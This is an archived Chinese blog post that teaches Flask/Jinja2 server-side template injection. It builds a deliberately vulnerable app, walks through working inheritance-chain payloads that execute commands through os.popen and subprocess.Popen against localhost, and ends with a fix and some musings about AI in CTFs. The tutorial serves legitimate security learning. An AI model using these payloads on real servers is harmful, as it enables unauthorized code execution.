---
title: SSTI study
author: Yolo の Blog
blog_name: Yolo の Blog
blog_url: https://www.yo1o.top/
source_url: https://www.yo1o.top/posts/ctf-study/ssti_study
published_at: '2026-12-14'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Yolo
- CTFer
- SRC
- cve
- agent
- pentest
summary: SSTI study 和一些对未来的碎碎念
license: 版权归原作者所有
content_hash: sha256:f186dfc553e4ac085feefde623b02d59138c091ddba1eef2a5971f4c16a7739a
---

> **原文标题**：SSTI study
> **作者 / 博客**：Yolo の Blog（[Yolo の Blog](https://www.yo1o.top/)）
> **原文链接**：<https://www.yo1o.top/posts/ctf-study/ssti_study>
> **发布日期**：2026-12-14 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 目录

热爱本身不求回报，但被看见的热爱能走得更远。

![微信 · 扫码赞助](./images/01.webp)

微信

![支付宝 · 扫码赞助](./images/02.webp)

支付宝

![以太坊 (ETH) · 扫码赞助](./images/03.webp)

以太坊 (ETH)

0%

![](./images/04.webp)

### 站点统计

已运行 52 天

最近更新于18 天前

累计记录 14.9k 字

已运行 52 天

## 相关文章

- [![BlockChain Reentrancy封面图](./images/05.webp)

  BlockChain Reentrancyctf-study · 2026-11-16](/posts/ctf-study/blockchain_reentrancy/)
- [CTF2 pwn 刷题小记wp-vault/ctf2 · 2026-11-19](/posts/wp-vault/ctf2/pwn/)

思维导图

1. [文章列表](/posts/)
2. ›ctf-study (2)[ctf-study2](/categories/ctf-study/)[wp-vault1](/categories/wp-vault/)[wp-vault/ctf21](/categories/wp-vault/ctf2/)[折腾记1](/categories/%E6%8A%98%E8%85%BE%E8%AE%B0/)
3. ›此文章

# SSTI study

2026年12月14日·[#ctf-study](/categories/ctf-study/)[CTF](/archive/?tag=CTF)/[SSTI](/archive/?tag=SSTI)·4736 字 24 分钟

浏览量加载中... 分享  朗读

最后更新于 2026-12-14，部分内容可能已过时

人工编写

SSTI study 和一些对未来的碎碎念

## what’s SSTI

想了解SSTI之前，需要清楚一个名词：模板引擎

这在web应用开发中是很常见的一个设计，它的设计初衷是：安全处理动态数据

但是有些粗心的开发者将用户的输入直接拼进模板字符串，用户输入就会被这个引擎当作授权代码解析执行，一些hacker就会利用这个设计，实现rce或其它漏洞利用，这就是所谓的SSTI（服务器模板注入）

在我们网安的圈子里，最常见的SSTI围绕在Python的Flask框架和Jinja2引擎

> 其它的引擎和框架太多，需要不断的积累，因此我不会在本文中都罗列到，不过核心漏洞成因还是一致的

先来细说下模板引擎的核心工作：把模板（一份带有特殊占位符的HTML文件）和数据（通常是数据库里的变量）结合起来，生成最终的网页，它允许在模板里写循环、条件判断，甚至调用函数，因此实现动态渲染

上述这些都是合理的使用，毕竟现在的Web应用要承载大量用户的访问，不大可能一个人一个前端，借助这个动态渲染可以非常方便管理，但是这些都有个大前提：传入数据的方式必须严格

安全的做法：把用户输入作为“变量”传递给模板，比如模板里写死`Welcome, {{ user }}`,然后通过参数把用户输入绑定到`user`这个变量上，引擎渲染的时候，只会把用户输入当成一个字符串填进去，哪怕输入的是`{{7*7}}`,这个时候，页面也只会显示 `Welcome, {{7*7}}`,而不是直接计算结果

与之相对，不安全的做法就是，开发者直接把用户输入拼接进模板字符串中，比如说用`%s`把用户输入拼进`Welcome, %s`这个模板中，此时用户输入就不再是单纯的数据，它成为了模板代码的一部分，比如说用户输入`{{7*7}}`,Jinja2引擎在渲染模板的时候，识别出这个`{{}}`是它的语法，它直接执行里面的表达式，导致渲染出来的页面是`Welcome, 49`

这和SQL注入的原理非常相似，都是把不可信的数据当作指令，只不过SQL注入攻击的是数据库查询语句，而模板注入攻击的是模板引擎的渲染逻辑，而且，模板注入往往比SQL注入更危险，因为它如果没沙箱或黑名单的话，会直接实现rce

## how to solve ssti

怎么解决ssti这类题呢？前提是熟悉引擎语法，就拿flask来说，我们必须精通python，特殊情况下，必须掌握手写继承链（这个嘛，在PyJail里常见，好，我后面会挑个时间写一篇的）

在传统手工人时代中，解决这类题目有个超级好用的工具：[焚靖](https://github.com/Marven11/FenJing)

挺震撼，他们居然还在持续更新维护，赞美开源！

他们文档写了挺多使用方法的，我就不赘叙了，我一般用的是`fenjing webui`，然后手动写相关指纹

本文中，我会简单用`fenjing`示范下，核心还是记录我自己是怎么手搓的payload

网上没找到直接给源码的题，我这里随手写一个有ssti注入漏洞的app.py吧

app.py显示更多显示更少

```python
from flask import Flask, request, render_template_string
app = Flask(__name__)

@app.route("/")def index():    name = request.args.get("name", "Guest")
    template = f"<h1>Hello, {name}!</h1>"
    return render_template_string(template)
if __name__ == "__main__":    app.run(debug=True)
```

显示更多显示更少

必须提前安装好flask库：`pip install flask`

![](./images/06.webp)

测试

### 焚靖一把梭

读过我的源码，或者不读，测试下，就知道我出的这个题接收的是键名为name的GET请求，那么回到WebUI,这样填数据

![](./images/07.webp)

fenjing

就这么ez

其实焚靖并不是万能的，在经历的很多场比赛中，我发现不少SSTI题目已经用不了这个工具了，它们有的需要进行身份校验，有的不管是测试成功或失败，都会触发一样的302跳转，焚靖很难适配那些题目了，如果还想体验焚靖的高效，那么必须自行二开或写个适配层，将焚靖爆破的payload打包好，按照正确的方式和目标进行交互，同时还得将响应结果整理成焚靖能理解的内容

总的来说，任务大，性价比不是太高，倒不如自行手搓payload

### 手搓Payload

遇到疑似SSTI的题（大多SSTI不会给我们源码的），可以使用`{{7*7}}`进行测试，一旦渲染结果是49，这就说明目标确实存在SSTI注入漏洞的，但是我比较常用的是`{{'7'*7}}`，就比如下面这样,一旦渲染出来7个7，这就说明目标一定是Jinja2模板，网上能找到很多适用这个模板的Payload的

```
http://127.0.0.1:5000/?name={{'7'*7}}
```

![](./images/08.webp)

7777777

确定目标其实是flask/Jinja2模板的SSTI了，接下来我们应该着手编写继承链了

手搓之前，有几个知识点必须掌握

- 对象：在Python中，一切皆为对象，当我们创建一个列表`[]`、一个字符串`""`或一个字典`{}`的时候，我们实际上是在创建不同类型的对象
- 继承：学Python的时候应该知道，对象是类的实例，类是对象的模板，当我们创建一个对象的时候，其实就创建了这个类的一个实例，在Python中，所有的类都继承于一个基类，我们可以通过一些方法，从创建的对象向上查找它的类，以及对应类父类，这样理解，我们从任意一个对象回到了类的端点，也就是基类，这个时候，我们从端点任意方向向下寻找我们想要的子类或对象，包括`os,system,eval`这样能帮我们实现rce的对象
- 魔术方法：我上面在继承里说的这些查找过程要怎么实现呢？Python中有一些类似`__class__`的魔术方法，我们可以通过拼接不同魔术方法来操控类，就能实现各种想要的操作

1. 找基类

在Python中，所有类最终都继承自一个特殊的基类，叫做object，这是所有类的祖先，拿到它就能获取Python中所有的子类，正常来说，我们都是以字符串、元组、字典、列表这种最基础的对象开始向上查找的

![](./images/09.webp)

object

不难发现，不管对象来自哪些类，它最后一定能指向基类object

这里有几个我常用的魔术方法：

```
__class__            类的一个内置属性，表示实例对象的类。__base__             类型对象的直接基类__bases__            类型对象的全部基类，以元组形式，类型的实例通常没有属性 __bases____mro__              查看继承关系和调用顺序，返回元组。此属性是由类组成的元组，在方法解析期间会基于它来查找基类
```

拿requests看看

![](./images/10.webp)

requests

通过`__mro__`，我可以很轻松的知道它所属的继承关系：`object -> module -> requests`

好啦，我们已经拿到基类了，接下来我们需要找能用的子类

2. 找子类

我们无非要做的是去读文件或直接拿shell，所以我们只要找和这两个相关的子类即可，如果直接在基类里遍历，一下子会获取超多超多子类，一层一层尝试魔术方法，工作量太大，因此我们借鉴其它师傅整理出来的成果就可以咯

下图给的例子的相当清晰

![](./images/11.webp)

常见payload

> 本图来自Hello-CTF[1](#user-content-fn-1)

这个怎么用嘞，比如说我们想用eval函数，我们并不需要认识类名(不少类名都能找到eval方法的，只是调用eval的方式基本一致)，只需要知道，这个类可以通过

```python
.__init__.__globals__.__builtins__['eval']('')
```

这个方式调用eval的模块就好了，这里的三个魔术方法作用如下：

```
__init__             初始化类，返回的类型是None__globals__          使用方式是 函数名.__globals__获取函数所处空间下可使用的module、方法以及所有变量。__builtins__         内建名称空间，内建名称空间有许多名字到对象之间映射，而这些名字其实就是内建函数的名称，对象就是这些内建函数本身
```

这样理解吧，我们借助基类和一些魔术方法可以获取到一些能用到的对象，但是对象不能拿来直接用，这个时候就需要`__init__`初始化一下，就像激活一下它，让我们拿到跳板去访问`__globals__`,接下来我们可以使用`__globals__`来获取对全局变量或模块的引用，至于`__builtins__`，它的作用是让Python查找名字的时候，如果局部和全局都找不到，就去内建名称空间里找，所以它本质上是”最后兜底用的名字表”

理论讲到这里就差不多了，直接去我出的题目里试试

首先拿到基类

```
http://127.0.0.1:5000/?name={{().__class__.__base__}}
```

![](./images/12.webp)

object

接下来我们枚举下object的所有子类，每个人的环境不太相同，因此得到结果可能有所差异，这很关键，不然后面的索引不同就不太好理解了

我们可以使用`.__subclasses__()`列出当前解释器里所有已经加载的类

```
http://127.0.0.1:5000/?name={{().__class__.__base__.__subclasses__()}}
```

返回的子类数量还是相当多的

![](./images/13.webp)

subprocess.popen

我用的比较多的，能直接拿来执行命令的其中一个子类就是`subprocess.Popen`

这里一个一个数索引太折磨人了，我自己编写了一个脚本,编写之前，我考虑过，输出的子类主要是这样的`[xx,xx,xx,xx]`，他们都是用逗号分割的，那么我为啥不看尖括号呢？一方面，我出的这题所有前端渲染都在一级标签里，html里的`<h1>`大概率会影响结果的正确性，另一方面，真有子类没有被尖括号包裹

![](./images/14.webp)

没有尖括号

index.py显示更多显示更少

```python
import reimport htmlimport requests
url = "http://127.0.0.1:5000/?name={{().__class__.__base__.__subclasses__()}}"target = "Popen"
raw = requests.get(url).texttext = html.unescape(raw)text = re.sub(r"^.*?\[", "", text, count=1)text = text.rsplit("]", 1)[0]
parts = [p.strip() for p in text.split(",")]
for i, part in enumerate(parts):    if target in part:        print(f"index {i}: {part}")
```

显示更多显示更少

![](./images/15.webp)

index

这个脚本稍微复杂的一点就是正则和html的一些转义符号的处理，见得多了，就熟练了

根据运行结果，我要找的这个索引在524，可以去验证下

```
http://127.0.0.1:5000/?name={{().__class__.__base__.__subclasses__()[524]}}
```

![](./images/16.webp)

right

好啦，我们已经找到合适的子类了，接下来就是实例化它并拿到命令输出，这个嘛，倒是不难了，回到我们前面引用的图片，我们可以走os模块，或者直接跑popen函数，具体做法如下：

```
http://127.0.0.1:5000/?name={{().__class__.__base__.__subclasses__()[524].__init__.__globals__['os'].popen('id').read()}}
```

![](./images/17.webp)

id

想跑popen函数的话，直接运行即可

```
http://127.0.0.1:5000/?name={{().__class__.__base__.__subclasses__()[524]('id',shell=True,stdout=-1).communicate()[0]}}
```

![](./images/18.webp)

popen

还是刨析下两个payload的区别，这两条payload的起点相同，都是通过`[524]`拿到了`subprocess.Popen`这个类，但是利用路径多样，前者借用`__init__`函数的全局命名空间字典确定`os`模块存在，长这个样子

![](./images/19.webp)

os

接下来借助`.__globals__['os']`拿到os模块，算是已经拿到shell了，那么为何我接下来跑的是popen函数？原因很简单，如果我使用的是`system('id')`，我很确定，命令被执行了，但是前端是无法返回运行结果的，直接跑一次试试

![](./images/20.webp)

0

0代表的是命令成功运行，但是前端根本看不到运行结果，我再运行了这个进行佐证

```html
http://127.0.0.1:5000/?name={{().__class__.__base__.__subclasses__()[524].__init__.__globals__['os'].system('id > id_log')}}
```

这个时候，app.py的路径下应该是有个id_log的，里面内容就是id的运行结果

![](./images/21.webp)

id_log

但是解决这类题目的话，我们必须想办法将回显外带，这就是为啥我要用popen+read了，popen可以捕获命令输出，read可以直接将输出打印到页面，这便是完整payload的原理

至于后者，则是直接实例化Popen，相当于直接执行python语句了，稍微拆解下：

- `().__class__.__base__.__subclasses__()[524]` → 拿到 `<class 'subprocess.Popen'>` 类对象
- `('id', shell=True, stdout=-1)` → 调用 `Popen` 的构造函数，相当于 Python 里 `subprocess.Popen('id', shell=True, stdout=-1)`，启动一个子进程执行 `id` 命令
- `.communicate()[0]` → 等待进程结束并读取标准输出，返回字节串，页面显示 `b'uid=...'`

因为Popen实例没有.read()方法的，因此我只能使用`.communicate()`打印输出

可以使用`.__dict__`查看类下的所有属性

```
http://127.0.0.1:5000/?name={{().__class__.__base__.__subclasses__()[524].__dict__}}
```

![](./images/22.webp)

communicate

看完所有属性，是找不到read的，因此我才用communicate的

上述两种payload都是可以的，殊途同归

## how to fix

前面介绍什么是SSTI的时候，我就有说过，SSTI的漏洞成因是开发者偷懒，直接将用户的输入拼接进模板，让模板引擎以为是授权代码，直接拿来执行了，那么修复方案就是整一个变量，装好用户的输入，然后模板只需要将这个变量渲染就好了，才不care这个变量里装了什么

app.py显示更多显示更少

```diff
from flask import Flask, request, render_template_string
app = Flask(__name__)

@app.route("/")def index():    name = request.args.get("name", "Guest")
   template = f"<h1>Hello, {name}!</h1>"   return render_template_string(template)   template = "<h1>Hello, {{ name }}!</h1>"   return render_template_string(template, name=name)

if __name__ == "__main__":    app.run(debug=True)
```

显示更多显示更少

![](./images/23.webp)

fix

就这样修复成功了，核心观念就是把用户输入从**模板代码降级为模板数据**，这两个的边界必须划分清楚，不然极易造成模板注入漏洞

## 一些碎碎念

---

> 单纯share最近的一些想法

就技术掌握程度来说，我心底是这样排序的：

纯手搓payload **>>** 脚本小子 > AI小子

注意，我这里用的是远大于这个符号哦，严格来说我也是个脚本小子呢，毕竟作为初学者，只能借鉴走在我们前面的大佬们，**追逐ta,成为ta,超越ta**，我相信那些大佬们也是这样过来的，至于AI小子，我心底其实并不是太看好，把一个题扔给LLM，然后就坐等flag，赛后也不研究下AI怎么得到的flag，这种参赛选手近年越来越多，造成整个圈子愈发焦躁，焦躁传染给其它师傅，让整个CTF比赛从技术碰撞变成Token对轰，出题的师傅也很苦恼啊，精心设计的好题被AI用暴力的方法解决，选手提交的WP尽是AI生成的，毫无人味，至少脚本小子还清楚，他们使用的脚本或一把梭工具适用于某些场景，大概了解一些知识点的，离线情况+禁用大模型的场景下，脚本小子肯定能完虐AI小子…

不少出题师傅总是考虑怎么防AI，采取的措施如下：

- 提示词投毒：放一些敏感内容、法律条约等内容到题目中，尝试触及模型的安全边界，让模型不给回复
- 大量的脑洞：古法CTF阶段，大量的脑洞还只能在Misc里看得到，但是没想到，现在其它方向为了防止AI一把梭，全靠脑洞或垃圾线索误导AI
- 纯黑盒+WAF
- …

措施相当多，似乎部分也挺有用，确实，AI真的解决不上来了，但是正常选手也无法解决了啊！提示词投毒倒是无所谓，选手能自行分辨，不过防AI的效果不佳，现在越来越多Cyber模型、DayBreak、CVP等红队模型一大把，这点投毒似乎只能影响普通模型呢，然后大量的脑洞嘛，这纯恶心选手了，就算选手老老实实对脑洞，也很难解决问题，唯一有用的地方就是大量消耗那些AI小子的token，这只会换来参赛选手的一致差评，至于纯黑盒和及其严格的WAF也是一样，让选手的解题体验愈发降低，这就造成出题者和解题者的巨大冲突

> 出题者：我精心设计的题目容易被AI一把梭，我往里面放点脑洞、投点毒吧

> 解题者：嗯，又来了一个题，丢给gpt吧，让gpt思考，刷会抖音后再看看，解决不出来了，就喷喷出题者吧，出的什么烂题

在这种情景下，传统CTF还能回归？此局无解！

我也是看到了新趋势，就是直接打Agent赛道，既然选手爱用AI，那就直接比比谁搭建的Agent好用，这倒也算顺应时代，不过那样的话，选手比拼的似乎不再是安全知识了，而是Agent编排，唉，确实偏离安全了，这些都是后话了，后面我也会写文章记录我自己编排Agent的学习过程

我并不排斥一把梭工具，但是我有个严格的使用限制，就是那些一键得flag的工具，我只能在比赛中使用，毕竟短时间搓payload的要求有点高，我还很菜呢，做不到，使用这些工具倒也不算什么丢人的事情，赛后掌握相关知识点，能自己吭哧吭哧手打一遍就算厉害，那种赛后吹自己用多少秒就解决问题，却不说自己的详细解题思路的人才算丢人呢！

至于AI大模型，我体验过的，能快速从知识库里找到相关考点，然后自动帮我们拿到答案，我们就能无脑CV提交flag了，第一次接触也就是图个新鲜，但是经历越来越多的比赛后，每个人都让AI接管，榜上选手很难看到真人，愈发感觉无趣，纯浪费时间，浪费生命

不过嘛，我也想明白了，别人怎么对待CTF和我无关，我喜欢的也不是CTF获奖，我单纯喜欢安全知识，喜欢攻破防护拿到shell的瞬间，因此接下来我打算沉淀一段时间，一方面把自己培养成全栈，另一方面打磨自己的CTF agent，可惜现在已经大三了，这会儿安全行情感觉有点玄乎，对我们这些从古法过渡过来的有点点不太友好，因此我打算考研，再逃避三年，相信届时，我能清楚自己未来要做什么

---

## Footnotes

1. 我也算初学者嘛，上网搜了不少在线资源，发现探姬他们的文章相当nice，里面有些图片相当好看，而且方便理解，我就礼貌借用咯，原文写得相当不错 : <https://hello-ctf.com/hc-web/ssti/> [↩](#user-content-fnref-1)

[Self-Hosted Remote](/posts/折腾记/self-hosted-remote/)

## 相关文章

- [![BlockChain Reentrancy封面图](./images/05.webp)

  BlockChain Reentrancyctf-study · 2026-11-16](/posts/ctf-study/blockchain_reentrancy/)
- [CTF2 pwn 刷题小记wp-vault/ctf2 · 2026-11-19](/posts/wp-vault/ctf2/pwn/)

### 评论区

目录文章评论

日历音乐主题

展开回顶部加友链

[ 音乐 ]

### 音乐

暂未播放

0:00/0:00

暂无歌词

找不到相关结果。

[ contents ]

[ 全部文章 ]

- 折腾记
- [Self-Hosted Remote](/posts/折腾记/self-hosted-remote/ "Self-Hosted Remote")
- ctf-study
- [SSTI study](/posts/ctf-study/ssti_study/ "SSTI study")
- [BlockChain Reentrancy](/posts/ctf-study/blockchain_reentrancy/ "BlockChain Reentrancy")
- wp-vault
- ctf2
- [CTF2 pwn 刷题小记](/posts/wp-vault/ctf2/pwn/ "CTF2 pwn 刷题小记")
